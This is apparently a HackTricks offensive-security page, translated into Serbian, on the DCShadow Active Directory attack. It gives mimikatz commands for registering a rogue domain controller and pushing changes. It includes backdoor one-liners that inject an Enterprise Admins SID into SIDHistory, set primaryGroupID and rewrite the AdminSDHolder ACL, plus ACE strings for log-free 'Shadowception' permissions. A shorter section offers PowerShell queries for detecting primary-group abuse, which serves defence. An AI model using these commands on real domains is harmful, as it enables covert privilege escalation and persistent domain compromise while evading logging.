# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

Региструје **нови контролер домена** у AD-у и користи га за **слање атрибута** (SIDHistory, SPN-ови...) одређеним објектима, а да при томе **не** оставља никакве **дневнике** о **изменама**. Потребне су вам привилегије **администратора домена (DA)** и морате бити унутар **коренског домена**.\
Imajte na umu da će se, ako koristite pogrešne podatke, pojaviti prilično ružni zapisi.<sup>[[2]](#references)</sup>

Za izvođenje napada potrebne su vam 2 instance mimikatz-a. Jedna od njih će pokrenuti RPC servere sa SYSTEM privilegijama (ovde treba da navedete izmene koje želite da izvršite), a druga instanca će se koristiti za prosleđivanje vrednosti:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Imajte na umu da **`elevate::token`** neće raditi u sesiji `mimikatz1`, jer ta komanda podiže privilegije niti, a potrebno je da podignemo **privilegije procesa**.\
Možete izabrati i objekat „LDAP“: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Izmene možete proslediti kao DA ili kao korisnik sa ovim minimalnim dozvolama:

- Na **objektu domena**:
  - _DS-Install-Replica_ (dodavanje/uklanjanje replike u domenu)
  - _DS-Replication-Manage-Topology_ (upravljanje topologijom replikacije)
  - _DS-Replication-Synchronize_ (sinhronizacija replikacije)
- Objekat **Sites** (i njegovi podređeni objekti) u **kontejneru Configuration**:
  - _Kreiranje deteta i brisanje deteta_
- Objekat **računara registrovanog kao DC**:
  - _WriteProperty_ (ne Write)
- **Ciljni objekat**:
  - _WriteProperty_ (ne Write)

Možete koristiti [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) da biste dodelili ove privilegije korisniku bez privilegija (imajte na umu da će to ostaviti neke zapise). Ovo je mnogo restriktivnije od DA privilegija.\
Na primer: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` To znači da korisnik _**student1**_ , kada je prijavljen na mašinu _**mcorp-student1**_ , ima DCShadow dozvole nad objektom _**root1user**_.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Korišćenje DCShadow-a za stvaranje pozadinskih vrata

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Zloupotreba primarne grupe, propusti u enumeraciji i otkrivanje

- `primaryGroupID` је посебан атрибут, одвојен од листе групе `member`. DCShadow/DSInternals може да га упише директно (нпр. да постави `primaryGroupID=512` за **Domain Admins**) без наметања ограничења од стране LSASS-а на рачунару, али AD и даље **премешта** корисника: промена PGID-а увек уклања чланство у претходној примарној групи (исто важи за било коју циљну групу), тако да не можете да задржите чланство у старој примарној групи.<sup>[[1]](#references)</sup>
- Подразумевани алати спречавају уклањање корисника из његове тренутне примарне групе (`ADUC`, `Remove-ADGroupMember`), па промена PGID-а обично захтева директно уписивање у директоријум (DCShadow/`Set-ADDBPrimaryGroup`).
- Приказивање чланства није доследно:
  - **Укључује** чланове одређене преко примарне групе: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Admin Center.
  - **Изоставља** чланове одређене преко примарне групе: `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit при прегледу атрибута `member`, `Get-ADUser <user> -Properties memberOf`.
- Рекурзивне провере могу да пропусте чланове примарне групе ако је **сама примарна група угнежђена** (нпр. PGID корисника упућује на угнежђену групу унутар Domain Admins); `Get-ADGroupMember -Recursive` или рекурзивни LDAP филтери неће вратити тог корисника осим ако се рекурзијом изричито не обухвате примарне групе.
- Трикови са DACL-ом: нападачи могу да **ускрате ReadProperty** над `primaryGroupID` код корисника (или над атрибутом групе `member` за групе које нису заштићене механизмом AdminSDHolder), скривајући ефективно чланство од већине PowerShell упита; `net group` ће и даље разрешити чланство. Групама заштићеним механизмом AdminSDHolder такве забране ће бити ресетоване.

Примери откривања и надгледања:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Упоредите привилеговане групе тако што ћете упоредити излаз команде `Get-ADGroupMember` са излазом команде `Get-ADGroup -Properties member` или са приказом у ADSI Edit-у, како бисте уочили неслагања настала због атрибута `primaryGroupID` или скривених атрибута.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception — додела дозвола за DCShadow помоћу DCShadow-а (без евиденције о измењеним дозволама)

Треба да додамо следеће ACE-ове са SID-ом нашег корисника на крај:<sup>[[2]](#references)</sup>

- На објекту домена:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- На објекту рачунара нападача: `(A;;WP;;;UserSID)`
- На објекту циљног корисника: `(A;;WP;;;UserSID)`
- На објекту Sites у контејнеру Configuration: `(A;CI;CCDC;;;UserSID)`

Да бисте добили тренутни ACE објекта: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

У овом случају треба да обавите **неколико измена**, а не само једну. У **сесији mimikatz1** (RPC сервер) користите параметар **`/stack` при свакој измени**. Затим треба само једном да употребите **`/push`** да бисте применили све наслагане измене са лажног сервера.

[**Више информација о DCShadow-у на сајту ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [TrustedSec — авантуре са понашањем, извештавањем и искоришћавањем примарних група](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [Опис DCShadow-а на сајту ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
